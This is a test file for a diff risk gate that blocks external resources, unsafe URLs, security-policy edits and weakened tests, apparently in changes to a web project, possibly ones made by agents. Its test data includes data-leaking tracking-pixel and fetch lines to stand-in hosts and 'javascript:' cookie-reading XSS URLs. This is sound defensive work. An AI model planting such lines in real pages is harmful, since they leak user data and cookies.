// @vitest-environment node
import { readFileSync } from 'node:fs'
import { describe, expect, it } from 'vitest'
import {
  evaluate,
  globToRegExp,
  parseAddedLines,
  parseDiffLines,
  parseNameStatus,
  parseNumstat,
  parseRawModes,
  type FileChange,
  type Policy,
} from '../gate.ts'

const shared = JSON.parse(
  readFileSync(new URL('../../policy/policy.json', import.meta.url), 'utf8'),
) as Policy

// A sample application layout, so the engine is tested independently of real targets.
const policy: Policy = {
  ...shared,
  contentLinks: {
    paths: ['src/content/*.json'],
    addedLinePattern: '"href"\\s*:\\s*"(?!#)',
    result: 'R1',
  },
  levels: {
    R0: { paths: ['src/content/*.json', 'src/theme/tokens.css'] },
    R1: {
      paths: [
        'src/components/**',
        'src/composables/**',
        'src/sections/**',
        'src/theme/**',
        'src/content/**',
        'src/App.vue',
        'e2e/**',
        'index.html',
      ],
    },
  },
}

const change = (path: string, overrides: Partial<FileChange> = {}): FileChange => ({
  path,
  status: 'M',
  added: 1,
  deleted: 1,
  addedLines: ['changed'],
  ...overrides,
})

describe('globToRegExp', () => {
  it.each([
    ['src/services/**', 'src/services/newsletter.ts', true],
    ['src/services/**', 'src/servicesX/a.ts', false],
    ['src/content/*.json', 'src/content/en.json', true],
    ['src/content/*.json', 'src/content/nested/en.json', false],
    ['tsconfig*.json', 'tsconfig.app.json', true],
    ['**/__tests__/**', 'src/sections/__tests__/Faq.spec.ts', true],
    ['src/**/__snapshots__/**', 'src/sections/__tests__/__snapshots__/a.snap', true],
  ])('%s matches %s: %s', (glob, path, expected) => {
    expect(globToRegExp(glob).test(path)).toBe(expected)
  })
})

describe('evaluate', () => {
  it('returns no level when nothing changed', () => {
    expect(evaluate(policy, []).level).toBeNull()
  })

  it('rates content-only changes R0', () => {
    const result = evaluate(policy, [change('src/content/en.json'), change('src/content/de.json')])
    expect(result.level).toBe('R0')
  })

  it('rates component changes R1', () => {
    expect(evaluate(policy, [change('src/sections/FaqSection.vue')]).level).toBe('R1')
  })

  it('rates changes outside allowed paths R2', () => {
    const result = evaluate(policy, [change('README.md')])
    expect(result.level).toBe('R2')
    expect(result.reasons.join()).toContain('outside allowed paths: README.md')
  })

  it.each([
    'src/config/env.ts',
    'src/services/newsletter.ts',
    '.github/workflows/pr-checks.yml',
    'scripts/gate.ts',
    'policy/policy.json',
    'package.json',
    'pnpm-lock.yaml',
    'AGENTS.md',
  ])('blocks %s as R3', (path) => {
    expect(evaluate(policy, [change(path)]).level).toBe('R3')
  })

  it('blocks a deleted forbidden file', () => {
    expect(evaluate(policy, [change('src/config/env.ts', { status: 'D' })]).level).toBe('R3')
  })

  it.each([
    '<script src="https://analytics.example.com/t.js"></script>',
    '<iframe src="https://maps.example.com/embed"></iframe>',
    "await fetch('https://other.example/collect')",
  ])('blocks an external resource in an allowed file: %s', (line) => {
    const result = evaluate(policy, [change('index.html', { addedLines: [line] })])
    expect(result.level).toBe('R3')
  })

  it.each([
    '<img src="https://track.other.example/p.gif" alt="">',
    '<img src="/hero.jpg" srcset="/hero.jpg 1x, https://cdn.other.example/hero.jpg 2x">',
    '<video src="//media.other.example/intro.mp4" autoplay></video>',
    '<source src="https://media.other.example/intro.webm" type="video/webm">',
    '<video poster="https://media.other.example/poster.jpg"></video>',
    '<form action="https://collect.other.example/subscribe" method="post">',
    "new Image().src = 'https://track.other.example/p.gif?d=' + data",
    "window.location.href = 'https://login.other.example'",
    "location.assign('https://login.other.example')",
    "window.open('https://login.other.example')",
    '<a href="javascript:alert(document.cookie)">Click</a>',
    '<a href="data:text/html,<script>alert(1)</script>">Click</a>',
  ])('blocks an external resource or unsafe URL as R3: %s', (line) => {
    const result = evaluate(policy, [
      change('src/sections/HeroSection.vue', { addedLines: [line] }),
    ])
    expect(result.level).toBe('R3')
  })

  it('blocks an external resource split over several lines', () => {
    const result = evaluate(policy, [
      change('index.html', {
        addedLines: [
          '    <link',
          '      rel="stylesheet"',
          '      href="https://cdn.other.example/a.css"',
          '    />',
        ],
      }),
    ])
    expect(result.level).toBe('R3')
    expect(result.blockedRules).toEqual(['external_resource_multiline'])
    expect(result.reasons.join()).toContain('across lines')
  })

  it('allows a local image', () => {
    const line = '<img src="/images/hero.jpg" alt="">'
    expect(
      evaluate(policy, [change('src/sections/HeroSection.vue', { addedLines: [line] })]).level,
    ).toBe('R1')
  })

  it('raises a content link that is not an anchor to R1', () => {
    const result = evaluate(policy, [
      change('src/content/en.json', {
        addedLines: ['        "href": "https://example.com/press"'],
      }),
    ])
    expect(result.level).toBe('R1')
    expect(result.reasons.join()).toContain('content link changed')
  })

  it('keeps an anchor link in content R0', () => {
    const result = evaluate(policy, [
      change('src/content/en.json', { addedLines: ['        "href": "#faq"'] }),
    ])
    expect(result.level).toBe('R0')
  })

  it('blocks a change to the content security policy', () => {
    const result = evaluate(policy, [
      change('index.html', {
        deletedLines: [
          '    <meta http-equiv="Content-Security-Policy" content="default-src \'self\'">',
        ],
        addedLines: ['    <meta charset="UTF-8">'],
      }),
    ])
    expect(result.level).toBe('R3')
    expect(result.reasons.join()).toContain('security control changed')
  })

  it.each(['120000', '160000'])('blocks a file with mode %s', (mode) => {
    const result = evaluate(policy, [change('src/content/link.json', { mode, status: 'A' })])
    expect(result.level).toBe('R3')
  })

  it('allows a plain external link', () => {
    const line = '<a href="https://maps.example.com/?q=Market+Square">Map</a>'
    expect(
      evaluate(policy, [change('src/sections/FaqSection.vue', { addedLines: [line] })]).level,
    ).toBe('R1')
  })

  it.each(["it.skip('works', () => {})", '// eslint-disable-next-line', '// @ts-ignore'])(
    'flags weakened checks as R2: %s',
    (line) => {
      const result = evaluate(policy, [
        change('src/sections/__tests__/Faq.spec.ts', { addedLines: [line] }),
      ])
      expect(result.level).toBe('R2')
    },
  )

  it.each([
    '// oxlint-disable-next-line no-unused-vars',
    "xit('works', () => {})",
    "xdescribe('nav', () => {})",
    "xtest('works', () => {})",
    "test.todo('works')",
    "describe.todo('nav')",
    "it.skipIf(true)('works', () => {})",
    "it.runIf(false)('works', () => {})",
    "it.fails('works', () => {})",
    '// @ts-nocheck',
  ])('flags a weakened test as R2: %s', (line) => {
    const result = evaluate(policy, [
      change('src/sections/__tests__/Faq.spec.ts', { addedLines: [line] }),
    ])
    expect(result.level).toBe('R2')
  })

  it('flags removed assertions in a test file as R2', () => {
    const result = evaluate(policy, [
      change('src/sections/__tests__/Faq.spec.ts', {
        deletedLines: ["    expect(wrapper.find('#faq').exists()).toBe(true)"],
        addedLines: ['    // checked elsewhere'],
      }),
    ])
    expect(result.level).toBe('R2')
    expect(result.reasons.join()).toContain('1 assertion(s) removed')
  })

  it('accepts a test whose assertions are rewritten, not removed', () => {
    const result = evaluate(policy, [
      change('src/sections/__tests__/Faq.spec.ts', {
        deletedLines: ["    expect(a).toBe('faqs')"],
        addedLines: ["    expect(a).toBe('faq')"],
      }),
    ])
    expect(result.level).toBe('R1')
  })

  it('flags a deleted test file as R2', () => {
    const result = evaluate(policy, [change('src/sections/__tests__/Faq.spec.ts', { status: 'D' })])
    expect(result.level).toBe('R2')
  })

  it('flags snapshot changes as R2', () => {
    const result = evaluate(policy, [
      change('src/sections/__tests__/__snapshots__/SiteFooter.spec.ts.snap'),
    ])
    expect(result.level).toBe('R2')
  })

  it('flags too many files as R2', () => {
    const files = Array.from({ length: 6 }, (_, i) => change(`src/components/C${i}.vue`))
    expect(evaluate(policy, files).level).toBe('R2')
  })

  it('flags too many lines as R2', () => {
    expect(
      evaluate(policy, [change('src/sections/FaqSection.vue', { added: 151, deleted: 0 })]).level,
    ).toBe('R2')
  })

  it('keeps the highest level and every reason', () => {
    const result = evaluate(policy, [change('src/content/en.json'), change('src/config/env.ts')])
    expect(result.level).toBe('R3')
    expect(result.reasons.some((r) => r.includes('forbidden path src/config/env.ts'))).toBe(true)
  })
})

describe('git output parsers', () => {
  it('collects deleted lines, including from deleted files', () => {
    const diff = [
      'diff --git a/src/a.spec.ts b/src/a.spec.ts',
      '--- a/src/a.spec.ts',
      '+++ b/src/a.spec.ts',
      '@@ -3 +3 @@',
      '-expect(a).toBe(1)',
      '--- not a header',
      '+// gone',
      '++++ not a header either',
      'diff --git a/src/gone.ts b/src/gone.ts',
      '--- a/src/gone.ts',
      '+++ /dev/null',
      '@@ -1 +0,0 @@',
      '-removed',
    ].join('\n')
    const { added, deleted } = parseDiffLines(diff)
    expect(deleted.get('src/a.spec.ts')).toEqual(['expect(a).toBe(1)', '-- not a header'])
    expect(added.get('src/a.spec.ts')).toEqual(['// gone', '+++ not a header either'])
    expect(deleted.get('src/gone.ts')).toEqual(['removed'])
  })

  it('parses name-status', () => {
    expect(parseNameStatus('M\tsrc/a.ts\nA\tsrc/b.ts\nD\tsrc/c.ts\n')).toEqual([
      { status: 'M', path: 'src/a.ts' },
      { status: 'A', path: 'src/b.ts' },
      { status: 'D', path: 'src/c.ts' },
    ])
  })

  it('reads the new file mode from raw output', () => {
    const modes = parseRawModes(
      ':100644 100644 abc1234 def5678 M\tsrc/a.ts\n:000000 120000 0000000 1234567 A\tsrc/link\n',
    )
    expect(modes.get('src/a.ts')).toBe('100644')
    expect(modes.get('src/link')).toBe('120000')
  })

  it('parses numstat, including binary files', () => {
    const stats = parseNumstat('3\t1\tsrc/a.ts\n-\t-\tpublic/logo.png\n')
    expect(stats.get('src/a.ts')).toEqual({ added: 3, deleted: 1 })
    expect(stats.get('public/logo.png')).toEqual({ added: 0, deleted: 0 })
  })

  it('collects added lines per file', () => {
    const diff = [
      'diff --git a/src/a.ts b/src/a.ts',
      '--- a/src/a.ts',
      '+++ b/src/a.ts',
      '@@ -1 +1 @@',
      '-old',
      '+new',
      'diff --git a/src/gone.ts b/src/gone.ts',
      '--- a/src/gone.ts',
      '+++ /dev/null',
      '-removed',
    ].join('\n')
    const lines = parseAddedLines(diff)
    expect(lines.get('src/a.ts')).toEqual(['new'])
    expect(lines.has('src/gone.ts')).toBe(false)
  })
})

it('only reports distinct R3 rules, independent of file order and private content', () => {
  const changes = [
    change('scripts/private.ts', {
      mode: '120000',
      addedLines: ['fetch(privateData)', 'fetch(otherData)', 'test.skip(privateData)'],
      deletedLines: ['Content-Security-Policy: private'],
      added: 200,
    }),
    change('src/config/private.ts'),
  ]
  for (const list of [changes, [...changes].reverse()]) {
    const result = evaluate({ ...policy, forbidUnlisted: true }, list)
    expect(result.level).toBe('R3')
    expect(result.blockedRules).toEqual([
      'forbidden_path',
      'special_file',
      'protected_line',
      'external_resource',
      'unlisted_path',
    ])
  }
})

it('does not report lower risk rules as blockers', () => {
  const result = evaluate(policy, [
    change('src/components/Demo.vue', { added: 200, addedLines: ['test.skip(privateData)'] }),
  ])
  expect(result.level).toBe('R2')
  expect(result.blockedRules).toEqual([])
  expect(evaluate(policy, []).blockedRules).toEqual([])
})
